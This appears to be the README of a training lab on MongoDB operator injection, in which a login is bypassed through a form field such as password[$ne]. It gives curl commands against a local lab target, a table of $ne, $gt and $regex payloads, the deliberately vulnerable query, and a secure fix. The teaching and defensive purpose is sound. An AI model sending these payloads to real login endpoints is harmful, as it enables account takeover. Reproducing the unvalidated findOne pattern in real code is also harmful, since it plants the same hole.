# Lab 06: NoSQL Injection (Operator Injection — Login Bypass)

- **Vulnerability Category**: NoSQL Injection (MongoDB operator injection)
- **Difficulty**: Beginner / Intermediate
- **Tech Stack**: Node.js 20 + Express + EJS + MongoDB 7 + Bcrypt
- **Roadmap Category**: 13 — NoSQL Injection
- **Docker Profile**: `nosql-01`

---

## 📖 Scenario Overview

**Meridian Labs** runs a modern spend-management platform for finance teams. The product includes a marketing site, a polished sign-in flow, and an authenticated dashboard with cards, transactions, API keys, and an executive vault.

Your target is the company's CFO, **Dr. Alex Mercer**. Meridian's login endpoint was written during a fast prototype phase and passes the submitted email and password directly into a MongoDB query. There is no type validation, and the legacy user record still stores a plaintext comparison value.

Can you get into the executive dashboard without knowing the CFO's password?

---

## 🧠 The Root Cause (Developer Mindset)

The vulnerable handler (`app/server.js`) does this:

```js
user = await users.findOne({ email, password });
```

Two things combine to make this exploitable:

1. **Express parses bracket notation into objects.** The app uses `express.urlencoded({ extended: true })`, which is standard behavior. A form field named `password[$ne]` becomes:
   ```js
   { password: { $ne: "anything" } }
   ```
2. **MongoDB receives the object as a query operator.** The final query becomes:
   ```js
   { email: "alex.mercer@meridian.io", password: { $ne: "anything" } }
   ```
   Since the victim's stored password is a string, `$ne: "anything"` is true. The query returns the CFO's user document, and the application starts an authenticated session for that account.

In other words: the application treats user-controlled form input as a *database query expression* instead of as plain data.

### Why `extended: true` is not the bug

Bracket parsing is a normal part of HTML form handling. The bug is that untrusted structured values are passed into a database query without validating their type. The secure version keeps the same form parser but rejects non-string values before MongoDB sees them.

---

## ⚡ Exploitation Walkthrough (Hacker Mindset)

### Step 1: Explore the product

Open the lab in a browser:

```text
http://127.0.0.1:8081
```

You'll see the Meridian marketing site. Use the demo account shown on the sign-in page to explore the product:

```text
robin.vance@meridian.io
attacker123
```

The dashboard shows the attacker's Starter plan. The CFO's executive vault and production API key are not visible.

### Step 2: Confirm normal login is required

Sign out and try to sign in as `alex.mercer@meridian.io` with a wrong password. The app returns `401` and does not create a session.

### Step 3: Inject the `$ne` operator

Use `curl` to submit a form field named `password[$ne]`:

```bash
curl -i -c cookies.txt -X POST http://127.0.0.1:8081/login \
  -d 'email=alex.mercer@meridian.io' \
  -d 'password[$ne]=anything'
```

The server responds with `302 Found` and `Location: /dashboard`. A session cookie is now stored in `cookies.txt`.

### Step 4: Open the CFO dashboard

```bash
curl -s -b cookies.txt http://127.0.0.1:8081/dashboard | grep -E "FLAG|sk_live"
```

You should see:

- **API Key**: `sk_live_meridian_7c1f9a2e4b6d8f0a`
- **Flag**: `FLAG{nosql_0p3r4t0r_1nj3ct10n_l0g1n_byp4ss}`

### Alternative operators

Any operator that makes the predicate true without knowing the password works:

| Form field | Parsed query | Result |
|---|---|---|
| `password[$ne]=x` | `{ password: { $ne: "x" } }` | Matches any string password |
| `password[$gt]=` | `{ password: { $gt: "" } }` | Matches any non-empty string |
| `password[$regex]=.*` | `{ password: { $regex: ".*" } }` | Matches any string |

These payloads target the `password` field, but the same flaw would apply to any field passed into the query — including login enumeration on `email`.

---

## 🛡️ How to Fix (The Secure Solution)

Switch `.env` to `MODE=secure` and rebuild:

```bash
make down LAB=nosql-01
make up LAB=nosql-01
```

The secure implementation in `app/server.js` makes three changes:

### 1. Enforce scalar types before the database

```js
if (typeof email !== "string" || typeof password !== "string") {
  return res.status(401).render("login", { error: "Invalid email or password." });
}
```

An object, array, or operator-shaped value can no longer reach MongoDB.

### 2. Query only by the unique identifier, then verify the password

```js
const user = await users.findOne({ email: email.trim().toLowerCase() });
const passwordMatches = user && bcrypt.compareSync(password, user.password_hash);
```

The password never becomes part of the database predicate.

### 3. Remove the legacy plaintext field and use generic errors

- The vulnerable build stores a plaintext `password` field for the comparison.
- The secure build seeds and keeps only `password_hash`; on startup it explicitly removes the legacy plaintext field.
- Login failures always return the same `401` message, preventing account enumeration.

Defense-in-depth additions worth mentioning in production:

- Rate-limit login attempts by IP and account
- Add a WAF rule or input schema validation at the edge
- Log and alert on operator keys such as `$ne`, `$gt`, `$regex`, and `$where`
- Use a schema validator (for example, Zod or Joi) at the route boundary

---

## 🚀 Running and Testing the Lab

### Automated verification

```bash
make up LAB=nosql-01
make test LAB=nosql-01
```

Or directly:

```bash
python labs/13-nosql-injection/nosql-01-login-bypass/exploit.py \
  --url http://127.0.0.1:8081
```

The script checks the baseline wrong-password rejection, verifies the normal attacker login, sends the operator payload, and confirms whether the CFO flag and API key are exposed.

### Test secure mode

```bash
# Set MODE=secure in .env, then:
make down LAB=nosql-01
make up LAB=nosql-01

python labs/13-nosql-injection/nosql-01-login-bypass/exploit.py \
  --url http://127.0.0.1:8081 \
  --expected-mode secure
```

The operator payload should return `401`, the dashboard should redirect to `/login`, and the exploit should report **EXPLOIT BLOCKED**.

### Reset the database

MongoDB data is stored in a named volume. To reseed from scratch:

```bash
make reset LAB=nosql-01
```

---

## 🏗️ Architecture & Ports

```text
Browser / exploit.py
        |
        | HTTP :8081
        v
nosql01-app  (Node 20 + Express + EJS)
        |
        | mongodb://nosql01-db:27017/meridian
        v
nosql01-db   (MongoDB 7, internal only)
```

| Service | Container | Internal Port | Host Port | Role |
|---|---|---|---|---|
| Meridian web app | `nosql01-app` | 3000 | **8081** | Marketing site, login, dashboard |
| MongoDB | `nosql01-db` | 27017 | none | Users and transaction data |

No victim bot is required: the vulnerability is exploitable directly from the login endpoint.

---

## 📁 Lab Layout

```text
labs/13-nosql-injection/nosql-01-login-bypass/
├── README.md
├── exploit.py
├── docker-compose.lab.yml
└── app/
    ├── Dockerfile
    ├── package.json
    ├── package-lock.json
    ├── server.js
    ├── public/style.css
    └── views/
        ├── landing.ejs
        ├── login.ejs
        └── dashboard.ejs
```

---

## 🎯 Learning Outcomes

- How MongoDB query operators work and why they are dangerous when user input is passed through untouched
- How Express form parsing turns `password[$ne]` into a query object
- Why type validation and parameterized data flow matter, even in NoSQL databases
- How to verify a login-bypass finding with a reproducible exploit script
- How to distinguish a vulnerable prototype from a secure authentication flow
